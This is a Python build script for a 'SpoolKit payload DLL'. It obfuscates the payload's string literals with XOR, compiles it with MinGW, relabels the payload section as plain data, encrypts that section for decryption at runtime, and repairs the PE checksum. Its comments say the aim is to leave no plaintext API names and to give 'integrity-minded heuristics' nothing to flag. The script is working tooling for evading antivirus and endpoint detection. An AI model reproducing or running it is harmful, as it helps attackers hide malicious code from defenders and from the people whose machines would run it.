#!/usr/bin/env python3
"""Build + harden the SpoolKit payload DLL (payload/payload.dll).

Pipeline:
  1. transform  XOR-encode every string literal in payload/payload.c and
                rewrite it as an SDEC(...) call (runtime decode into rotating
                static buffers). Output: payload/payload.obf.c
  2. compile    MinGW gcc, -nostdlib, entry point = DllMain. The plaintext
                stub (.text) holds only the self-decrypt logic; the payload
                lives in the .dat2 section.
  3. demote     (optional) flip .dat2 from executable to plain data in the
                section header, so on disk it is just a high-entropy data
                section (the stub re-protects it before jumping).
  4. encrypt    XOR the .dat2 section bytes with a xorshift32 stream (same
                stream the stub replays at load) and fix the PE checksum.

After this, the on-disk DLL contains:
  - import table: kernel32!LoadLibraryA / GetProcAddress / VirtualProtect only
  - no plaintext payload strings or API names (all SDEC-encoded)
  - the payload code encrypted inside .dat2

Usage:
  python3 payload_build.py [--gcc x86_64-w64-mingw32-gcc] [--no-demote]
"""
import os
import re
import struct
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
SRC = os.path.join(HERE, 'payload', 'payload.c')
OBF = os.path.join(HERE, 'payload', 'payload.obf.c')
DLL = os.path.join(HERE, 'payload', 'payload.dll')

SECTION = b'.dat2'
SEED = 0x5EEDC0DE
SLOTS = 8
LITERAL_RE = re.compile(r'"(?:\\.|[^"\\])*"')


def c_unescape(s):
    """Decode a C string literal (with quotes) into its actual bytes."""
    body = s[1:-1]
    out = bytearray()
    i = 0
    while i < len(body):
        c = body[i]
        if c == '\\' and i + 1 < len(body):
            n = body[i + 1]
            if n == 'n':
                out.append(0x0A); i += 2; continue
            if n == 'r':
                out.append(0x0D); i += 2; continue
            if n == 't':
                out.append(0x09); i += 2; continue
            if n == '0':
                out.append(0x00); i += 2; continue
            if n == 'x':
                out.append(int(body[i + 2:i + 4], 16)); i += 4; continue
            out.append(ord(n)); i += 2; continue   # \\ \" \' etc.
        out.append(ord(c)); i += 1
    return bytes(out)


def transform():
    """Rewrite payload.c string literals as SDEC(...) encoded calls."""
    src = open(SRC, encoding='utf-8').read()
    idx = 0

    def repl(m):
        nonlocal idx
        raw = c_unescape(m.group(0))
        if len(raw) >= 512:
            raise SystemExit('[!] literal longer than SDEC buffer (512): %r' % raw[:64])
        key = (0x80 + ((idx * 37 + len(raw) * 13) & 0x7F)) & 0xFF
        slot = idx % SLOTS
        idx += 1
        enc = ','.join('0x%02X' % (b ^ key) for b in raw)
        return 'SDEC(%d, 0x%02X, %d, (const unsigned char[]){%s})' % (slot, key, len(raw), enc)

    lines = src.split('\n')
    out = []
    for line in lines:
        if line.lstrip().startswith('#'):
            out.append(line)          # leave preprocessor lines (PAYSEC etc.) alone
        else:
            out.append(LITERAL_RE.sub(repl, line))
    open(OBF, 'w', encoding='utf-8').write('\n'.join(out))
    print('[+] string transform: %d literals -> SDEC() -> %s' % (idx, OBF))


def compile_payload(gcc='x86_64-w64-mingw32-gcc'):
    cmd = [gcc, '-shared', '-nostdlib', '-fno-builtin', '-mno-stack-arg-probe',
           '-Os', '-s', '-o', DLL, OBF, '-lkernel32', '-lgcc', '-Wl,-e,DllMain']
    print('[+] compiling: %s' % ' '.join(cmd))
    subprocess.run(cmd, check=True)


def demote_section(objcopy='objcopy'):
    """Flip .dat2 from code to data characteristics in the PE header."""
    cmd = [objcopy, '--set-section-flags', SECTION.decode() + '=alloc,load,readonly,data', DLL]
    print('[+] demoting section flags: %s' % ' '.join(cmd))
    subprocess.run(cmd, check=True)


def xorshift_stream(seed, n):
    x = seed
    out = bytearray()
    for _ in range(n):
        x ^= (x << 13) & 0xFFFFFFFF
        x ^= (x >> 17)
        x ^= (x << 5) & 0xFFFFFFFF
        x &= 0xFFFFFFFF
        out.append(x & 0xFF)
    return bytes(out)


def pe_sections(data):
    if data[:2] != b'MZ':
        raise ValueError('not a PE image')
    e_lfanew = struct.unpack_from('<I', data, 0x3C)[0]
    if data[e_lfanew:e_lfanew + 4] != b'PE\x00\x00':
        raise ValueError('bad PE signature')
    nsec = struct.unpack_from('<H', data, e_lfanew + 6)[0]
    opt = struct.unpack_from('<H', data, e_lfanew + 20)[0]
    sec_off = e_lfanew + 24 + opt
    secs = []
    for i in range(nsec):
        off = sec_off + i * 40
        name = data[off:off + 8].rstrip(b'\x00')
        vsize, vaddr, rawsize, rawptr = struct.unpack_from('<IIII', data, off + 8)
        secs.append((name, vaddr, vsize, rawsize, rawptr))
    return secs, e_lfanew, opt


def pe_checksum(data):
    """Image checksum (same algorithm as MapFileAndCheckSum)."""
    csum = 0
    for i in range(0, len(data) - 1, 2):
        csum = (csum + (data[i] | (data[i + 1] << 8))) & 0xFFFFFFFF
        csum = ((csum >> 16) + (csum & 0xFFFF)) & 0xFFFFFFFF
    if len(data) % 2:
        csum = (csum + data[-1]) & 0xFFFFFFFF
        csum = ((csum >> 16) + (csum & 0xFFFF)) & 0xFFFFFFFF
    return (csum + len(data)) & 0xFFFFFFFF


def encrypt_section(path=DLL, section=SECTION, seed=SEED):
    data = bytearray(open(path, 'rb').read())
    secs, e_lfanew, opt = pe_sections(bytes(data))
    for (name, vaddr, vsize, rawsize, rawptr) in secs:
        if name != section:
            continue
        stream = xorshift_stream(seed, rawsize)
        for i in range(rawsize):
            data[rawptr + i] ^= stream[i]
        # fix the checksum (Windows ignores it for user-mode DLLs, but keep it
        # valid so integrity-minded heuristics have nothing to flag)
        # CheckSum lives at offset 64 of the optional header (PE32 and PE32+)
        chk_off = e_lfanew + 24 + 64
        struct.pack_into('<I', data, chk_off, 0)
        struct.pack_into('<I', data, chk_off, pe_checksum(bytes(data)))
        open(path, 'wb').write(bytes(data))
        print('[+] encrypted section %s (%d bytes @ file offset 0x%X)' % (section.decode(), rawsize, rawptr))
        return True
    raise ValueError('section %s not found in %s' % (section.decode(), path))


def build(gcc='x86_64-w64-mingw32-gcc', objcopy='objcopy', demote=True):
    transform()
    compile_payload(gcc)
    if demote:
        try:
            demote_section(objcopy)
        except (subprocess.CalledProcessError, FileNotFoundError) as e:
            print('[!] section demote failed (%s) — leaving .dat2 executable (functionally fine)' % e)
    encrypt_section()


if __name__ == '__main__':
    args = sys.argv[1:]
    gcc = 'x86_64-w64-mingw32-gcc'
    demote = True
    if '--gcc' in args:
        gcc = args[args.index('--gcc') + 1]
    if '--no-demote' in args:
        demote = False
    build(gcc=gcc, demote=demote)
